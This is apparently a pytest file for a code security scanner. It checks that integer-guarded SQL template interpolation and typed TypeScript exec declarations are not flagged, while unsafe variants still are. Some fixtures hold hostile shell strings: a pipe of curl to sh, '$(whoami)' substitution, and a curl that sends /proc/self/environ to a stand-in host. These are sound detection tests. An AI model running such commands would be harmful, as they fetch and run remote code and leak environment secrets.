"""Issue 299: two false positives found from the llm-externalizer reductions.

1. ``CMD_INJECTION`` on ``db.exec(`PRAGMA busy_timeout = ${t}`)`` right after an integer guard
   that throws: an integer cannot carry shell or SQL syntax. Any unguarded, wrongly guarded,
   reassigned or mixed interpolation still fires.
2. ``RC-123`` (Python ``exec``) on a TypeScript method signature ``exec(sql: string): void`` in a
   ``.ts`` file. A typed first parameter is a declaration, not a call; ``exec(payload)`` still fires.
"""

from __future__ import annotations

import sys
from pathlib import Path

SCRIPTS = Path(__file__).resolve().parent.parent / "scripts"
if str(SCRIPTS) not in sys.path:
    sys.path.insert(0, str(SCRIPTS))

import cpv_skillaudit_native as native  # noqa: E402
import cpv_validation_common as cvc  # noqa: E402
import validate_security as vs  # noqa: E402


def _cmd_injection(src: str, path: str = "scripts/a.ts") -> list[dict]:
    return [r for r in native.scan_content(src, path) if r.get("ruleId") == "CMD_INJECTION" and not r.get("suppressed")]


def _fn(body: str) -> str:
    return "export function f(db: Db, t: number, n: number, name: string): void {\n" + body + "}\n"


_GUARD = '  if (!Number.isInteger(t) || t < 0) throw new RangeError("bad");\n'
_EXEC = "  db.exec(`PRAGMA busy_timeout = ${t}`);\n"


def test_integer_guarded_interpolation_is_not_command_injection() -> None:
    assert _cmd_injection(_fn(_GUARD + _EXEC)) == []


def test_guard_on_the_next_line_after_the_if_is_accepted() -> None:
    guard = "  if (!Number.isSafeInteger(t))\n    throw new RangeError('bad');\n"
    assert _cmd_injection(_fn(guard + _EXEC)) == []


def test_unguarded_interpolation_still_fires() -> None:
    assert _cmd_injection(_fn(_EXEC)) != []


def test_a_guard_on_another_variable_does_not_clear_it() -> None:
    guard = '  if (!Number.isInteger(n)) throw new RangeError("bad");\n'
    assert _cmd_injection(_fn(guard + _EXEC)) != []


def test_a_guard_that_does_not_stop_execution_does_not_clear_it() -> None:
    guard = "  if (!Number.isInteger(t)) console.log('bad');\n"
    assert _cmd_injection(_fn(guard + _EXEC)) != []


def test_reassignment_after_the_guard_does_not_clear_it() -> None:
    reassigned = "  t = name;\n"
    assert _cmd_injection(_fn(_GUARD + reassigned + _EXEC)) != []


def test_a_second_unguarded_interpolation_still_fires() -> None:
    src = _fn(_GUARD + "  db.exec(`PRAGMA busy_timeout = ${t}; ${name}`);\n")
    assert _cmd_injection(src) != []


def test_a_non_identifier_interpolation_still_fires() -> None:
    src = _fn(_GUARD + "  db.exec(`PRAGMA busy_timeout = ${t + name}`);\n")
    assert _cmd_injection(src) != []


def test_concatenation_after_the_template_still_fires() -> None:
    src = _fn(_GUARD + "  db.exec(`PRAGMA busy_timeout = ${t}` + name);\n")
    assert _cmd_injection(src) != []


def test_a_guard_in_an_earlier_function_does_not_clear_it() -> None:
    other = "export function g(t: number): void {\n" + _GUARD + "}\n"
    assert _cmd_injection(other + _fn(_EXEC)) != []


def test_a_guard_joined_with_and_does_not_dominate_the_call() -> None:
    # `!isInteger(t) && strict` throws only when strict is true: t can reach exec as a string.
    guard = "  if (!Number.isInteger(t) && name) throw new RangeError('bad');\n"
    assert _cmd_injection(_fn(guard + _EXEC)) != []


def test_a_guard_inside_a_closed_nested_block_does_not_dominate_the_call() -> None:
    nested = "  if (name) {\n    if (!Number.isInteger(t)) throw new RangeError('bad');\n  }\n"
    assert _cmd_injection(_fn(nested + _EXEC)) != []


def test_a_guard_with_a_ternary_in_its_condition_does_not_dominate_the_call() -> None:
    guard = "  if (!Number.isInteger(t) || (name ? t < 0 : false)) throw new RangeError('bad');\n"
    assert _cmd_injection(_fn(guard + _EXEC)) != []


def test_a_braced_guard_at_the_calls_block_level_is_accepted() -> None:
    guard = "  if (!Number.isInteger(t)) {\n    throw new RangeError('bad');\n  }\n"
    assert _cmd_injection(_fn(guard + _EXEC)) == []
    assert _cmd_injection(_fn(guard + _EXEC)) == []


def _exec_of(text: str) -> str:
    return "  db.exec(`" + text + "`);\n"


def test_guarded_integer_does_not_clear_a_static_pipe_to_shell() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("curl https://x.example/${t} | sh"))) != []


def test_guarded_integer_does_not_clear_a_static_shell_chain() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("ls ; curl x.example ${t}"))) != []


def test_guarded_integer_does_not_clear_a_static_command_substitution() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("echo $(whoami) ${t}"))) != []


def test_guarded_integer_does_not_clear_a_static_environ_exfiltration() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("curl x.example /proc/self/environ ${t}"))) != []


def test_guarded_integer_does_not_clear_a_glob_or_quote_in_the_static_text() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("ls *${t}"))) != []
    assert _cmd_injection(_fn(_GUARD + _exec_of("echo '${t}"))) != []


def test_a_guarded_pragma_with_plain_words_is_still_cleared() -> None:
    assert _cmd_injection(_fn(_GUARD + _exec_of("PRAGMA busy_timeout = ${t}"))) == []


def test_a_guard_under_a_braceless_parent_if_does_not_dominate_the_call() -> None:
    # The guard's own indent is deeper than the call's, so it is the body of the braceless parent.
    src = _fn("  if (name)\n    if (!Number.isInteger(t)) throw new RangeError('bad');\n" + _EXEC)
    assert _cmd_injection(src) != []


def test_mixed_tab_and_space_indentation_fails_closed() -> None:
    guard = "\tif (!Number.isInteger(t)) throw new RangeError('bad');\n"
    assert _cmd_injection(_fn(guard + _EXEC)) != []


def test_guard_and_call_squeezed_on_one_line_fail_closed() -> None:
    one = "  if (!Number.isInteger(t)) throw new RangeError('bad'); db.exec(`PRAGMA busy_timeout = ${t}`);\n"
    assert _cmd_injection(_fn(one)) != []

def _rc123(src: str, path: str) -> list[str]:
    report = cvc.ValidationReport()
    vs.scan_for_injection(src, path, report)
    return [r.message or "" for r in report.results if "RC-123" in (r.message or "")]


def test_a_typed_exec_member_in_a_ts_file_is_not_a_call() -> None:
    src = "export function setT(db: { exec(sql: string): void }, t: number): void {\n  void db;\n}\n"
    assert _rc123(src, "scripts/a.ts") == []


def test_a_typed_exec_member_in_an_interface_is_not_a_call() -> None:
    src = "interface Db {\n  exec(sql: string): void;\n}\n"
    assert _rc123(src, "src/db.ts") == []


def test_an_exec_call_with_a_variable_in_a_ts_file_still_fires() -> None:
    assert _rc123("const out = exec(payload);\n", "scripts/a.ts") != []


def test_an_exec_call_with_a_ternary_in_a_ts_file_still_fires() -> None:
    assert _rc123("const out = exec(flag ? a : b);\n", "scripts/a.ts") != []


def test_a_python_exec_call_still_fires() -> None:
    assert _rc123("exec(payload)\n", "scripts/a.py") != []
